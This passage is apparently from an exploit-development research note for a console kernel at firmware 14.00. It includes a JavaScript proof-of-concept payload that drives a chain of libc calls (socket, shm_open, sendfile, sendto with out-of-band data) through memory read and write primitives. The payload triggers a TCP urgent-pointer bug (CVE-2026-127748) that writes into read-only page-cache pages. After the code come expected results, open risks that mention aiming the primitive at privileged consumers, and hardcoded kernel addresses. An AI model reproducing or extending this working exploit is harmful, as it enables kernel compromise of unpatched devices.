globalThis.POC_ROUNDS = 1;
let P198 = null;

function p198_pat(i) { return (i * 73 + 0x5a) & 0xff; }
function p198_fill(p, n) { for (let i = 0; i < n; i++) write8(p + i, p198_pat(i)); }
function p198_str(s) {
  const p = malloc(s.length + 1);
  for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
  write8(p + s.length, 0);
  return p;
}

function poc_run() {
  const LK = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => LK + rva;
  const socket = S(0x1bb10), bind = S(0x1d210), listen = S(0x1b710);
  const getsockname = S(0x1d3f0), connect = S(0x1cbe0), accept = S(0x1b430);
  const close = S(0x1c500), setsockopt = S(0x1c420);
  const read = S(0x1b8d0), write = S(0x1b830), lseek = S(0x1cf50);
  const ftruncate = S(0x1b9f0), fchmod = S(0x1bd50);
  const sendto = S(0x1d970), recvfrom = S(0x1cd70), sendfile = S(0x1da50);
  const shm_open = S(0x1d9d0), shm_unlink = S(0x1d430);

  const pat = malloc(P198_CHUNK); p198_fill(pat, P198_CHUNK);
  const after = malloc(P198_CHUNK);
  const drain = malloc(0x4000);
  const saBind = malloc(16);
  write8(saBind + 0, 16); write8(saBind + 1, 2);
  write8(saBind + 2, 0); write8(saBind + 3, 0);
  write32(saBind + 4, 0x0100007f);
  const saOut = malloc(16); for (let i = 0; i < 16; i++) write8(saOut + i, 0);
  const salen = malloc(4); write32(salen, 16);
  const oob = malloc(1); write8(oob, 0x41);
  const sbytes = malloc(8); write32(sbytes, 0); write32(sbytes + 4, 0);
  const sndbuf = malloc(4); write32(sndbuf, P198_S + 0x10000);
  const rcvbuf = malloc(4); write32(rcvbuf, 0x10000);
  const rcvto = malloc(16); write64(rcvto, 1); write64(rcvto + 8, 0);
  const name = p198_str('/probe198');

  P198 = { pat, after, sbytes };
  globalThis.PROBE_OUTPUTS = [
    { tag: 'p198_pat', addr: pat + 0x54c0, length: 0x80 },
    { tag: 'p198_after', addr: after + 0x54c0, length: 0x80 },
    { tag: 'p198_sbytes', addr: sbytes, length: 8 },
  ];

  const calls = [
    { address: shm_unlink, args: [name], tag: 'unlink0' },
    { address: socket, args: [2, 1, 0], tag: 'srv' },
    { address: bind, args: [5, saBind, 16], tag: 'bind' },
    { address: listen, args: [5, 1], tag: 'listen' },
    { address: getsockname, args: [5, saOut, salen], tag: 'gname' },
    { address: socket, args: [2, 1, 0], tag: 'cli' },
    { address: connect, args: [8, saOut, 16], tag: 'connect' },
    { address: accept, args: [5, 0, 0], tag: 'conn' },
    { address: shm_open, args: [name, 0x202, 0x180], tag: 'shm_w' },
    { address: ftruncate, args: [10, P198_S], tag: 'trunc' },
    { address: write, args: [10, pat, 0x8000], tag: 'w0' },
    { address: write, args: [10, pat, 0x8000], tag: 'w1' },
    { address: write, args: [10, pat, P198_S - 0x10000], tag: 'w2' },
    { address: fchmod, args: [10, 0x124], tag: 'chmod' },
    { address: close, args: [10], tag: 'close_w' },
    { address: shm_open, args: [name, 0, 0], tag: 'shm_r' },
    { address: setsockopt, args: [8, 0xffff, 0x1001, sndbuf, 4], tag: 'sndbuf' },
    { address: setsockopt, args: [9, 0xffff, 0x1002, rcvbuf, 4], tag: 'rcvbuf' },
    { address: setsockopt, args: [9, 0xffff, 0x1006, rcvto, 16], tag: 'rcvto' },
    { address: sendfile, args: [10, 8, 0, P198_S, 0, sbytes], stack_args: [0], tag: 'sendfile' },
    { address: sendto, args: [8, oob, 1, 1, 0, 0], tag: 'oob' },
    { address: close, args: [8], tag: 'close_cli' },
  ];
  for (let i = 0; i < 9; i++)
    calls.push({ address: recvfrom, args: [9, drain, 0x4000, 0, 0, 0], tag: 'drain' + i });
  calls.push({ address: lseek, args: [10, 0, 0], tag: 'l0' });
  calls.push({ address: read, args: [10, after, 0x8000], tag: 'post' });
  calls.push({ address: shm_unlink, args: [name], tag: 'unlink1' });
  return calls;
}

function poc_finish() {
  if (!P198) return;
  const { pat, after, sbytes } = P198;
  const sv = stage_view, base = native_context.stage.backing;
  const u64 = (p) => BigInt(sv.getUint32(p - base, true)) |
                     (BigInt(sv.getUint32(p - base + 4, true)) << 32n);
  let first = -1;
  for (let i = 0; i < P198_CHUNK; i++) {
    if (read8(after + i) !== p198_pat(i)) { first = i; break; }
  }
  const s = u64(sbytes);
  if (first < 0) {
    const t = `NO_CHANGE|sbytes=0x${s.toString(16)}|target=0x${P198_TARGET.toString(16)}`;
    beacon('P198', t); poc_screen('[P198] ' + t);
    return;
  }
  let run = 0;
  while (run < 64 && read8(after + first + run) === p198_pat(first + 1 + run)) run++;
  const t = `HIT off=0x${first.toString(16)}|target=0x${P198_TARGET.toString(16)}` +
            `|sbytes=0x${s.toString(16)}|exp=0x${p198_pat(first).toString(16)}` +
            `|got=0x${read8(after + first).toString(16)}|run=${run}`;
  beacon('P198', t); poc_screen('[P198] ' + t);
}
```

Notes on the skeleton:

- `fchmod` is best-effort. If the shm file's vnode ops reject it, the
  `shm_open(O_RDONLY)` fd is still read-only.
- `read(10, after, 0x8000)` is after all drains; if the transfer was shorter
  than 0x8000, `read` returns less and the tail of `after` is stale. Check the
  return of the last `read` in a real run; the `sbytes` beacon catches it.
- The nine blocking `recvfrom`s are the confirmed probe64 shape. With
  `SO_RCVTIMEO=1s`, a stalled connection returns `EAGAIN` instead of hanging.
  If `MSG_DONTWAIT` is preferred, pass `0x80` and increase the count.
- `close(cli)` before the drains is deliberate: it sends FIN after the queued
  data, so the receiver's `recv` eventually returns 0.

### 4.6 Expected positive

- `sendfile` returns 0, `sbytes = 0x154e8`.
- `P198` beacon/console:
  `HIT off=0x54e8|target=0x54e8|sbytes=0x154e8|exp=0x..|got=0x..|run>=16`.
- `run` is the length of the shifted run. A positive with `off != target`
  means the urgent pointer wrapped at a different 64 KiB boundary; record it
  and adjust `S`/the drain count.
- `NO_CHANGE` means either the shm path did not produce sf_buf-backed data,
  the target was already in flight, or the drain did not reach the wrapped
  segment. Do not read it as "patched" without the kernel evidence in §1.

---

## 5. Open risks

1. **No writable directory.** The literal scratch-file requirement is blocked
   on this sandbox. POSIX shm is the best self-owned substitute but is
   unproven for `sendfile` on this build; the probe must beacon the
   `shm_open` result and fall back only with operator approval.
2. **`sendfile` on `DTYPE_SHM` may not use the same pager path.** The dispatch
   exists (`0x80a4141a`), but the sf_buf backing of a shm object's pages is
   not hardware-confirmed. A `NO_CHANGE` on the shm object is ambiguous until
   the same run also tries a known-good vnode file.
3. **Fd base instability.** probe64/65 hardcoded 5/8/9/10 and worked, but
   probe90 showed the base can shift. Never blind-fire the hardcoded plan;
   use `POC_PREV` or the in-round `mov edi,[slot]` trick.
4. **Target offset vs initial in-flight data.** `target = sbytes & 0xffff`
   must be beyond the bytes already sent before the OOB is queued. The
   confirmed 0x54e8 is safe; 0x2ffe/0x3000 were not. If the shm path has a
   different MSS/cwnd, the safe window may move.
5. **Page/segment extent.** The VM page is 16 KiB (`0x4000`), but the bcopy
   length is bounded by the segment mbuf (`m_len - cnt - 1`). A target near a
   segment boundary can produce a short shift or zero length; a target in the
   middle of a segment produces the full tail shift. Do not assume a 4 KiB
   collateral.
6. **Drain stalls.** A blocking `recv` after a failed setup can hang the ROP
   chain. `SO_RCVTIMEO` or `MSG_DONTWAIT` is mandatory for a safe probe.
7. **Shm object reuse.** A fixed name can inherit a page that a previous run
   already shifted; `shm_unlink` before create (or a per-run nonce) is
   required. The page cache is coherent, so a stale object hides the signal.
8. **Destructive by design.** A 1-byte deletion plus a tail shift in a live
   code page will crash its consumer. The scratch probe is safe only because
   the object is private; never point it at a font/library the browser is
   using, and never at a privileged consumer until the target is understood.
9. **`sbytes` can be short.** If the send buffer is clamped (`sb_max`,
   RLIMIT) or the socket is non-blocking, `sbytes < file_size` and the target
   moves to `sbytes & 0xffff`. Use `nbytes=0`/EOF and a large `SO_SNDBUF`, and
   record `sbytes`.
10. **The fix is not in 14.00.** The 2026-11-17 patch adds an `M_WRITABLE`
    branch (a copy for read-only mbufs). The 14.00 function has no such
    branch; a future firmware could. Re-check the bytes at
    `0xffffffff809eb210` before reusing this on another build.

---

## 6. References / local artefacts

- `dump/kernel_1400/kernel_1400.elf` — 14.00 kernel image (text base
  `0xffffffff80210000`).
- `dump/sysent_1400.csv` — syscall table used in §2.
- `dump/kdisasm/_index.csv` — function bounds (module labels in the
  `0x809e...`/`0x80a4...` regions are unreliable; addresses above were
  recovered by xref/disassembly, not by the module column).
- `research/kernel_landscape_1400.md` §3.1 — original candidate write-up
  (its naive trigger shape is corrected in §3.1 here).
- `research/hardware_results.md` — 2026-11-30 probe64/65 confirmation.
- `PAGE_CACHE_WRITE_CONFIRMED.md` — confirmed primitive, target formula and
  exploitation directions.
- `document/en/ps5/src/poc/payload.probe64.js`, `payload.probe65.js` — the
  confirmed hardware probes.
- FreeBSD-SA-26:93.tcp / CVE-2026-127748 (2026-11-17), and the 14.x patch
  `https://security.freebsd.org/patches/SA-26:93/tcp-14.patch`.
- FreeBSD `releng/11.4`: `sys/netinet/tcp_input.c` (`tcp_pulloutofband`,
  `tcp_do_segment`), `sys/netinet/tcp_output.c` (`th_urp`),
  `sys/netinet/tcp_usrreq.c` (`snd_up = snd_una + sbavail`),
  `sys/kern/kern_sendfile.c`, `sys/kern/uipc_mbuf.c` (`m_copym`).
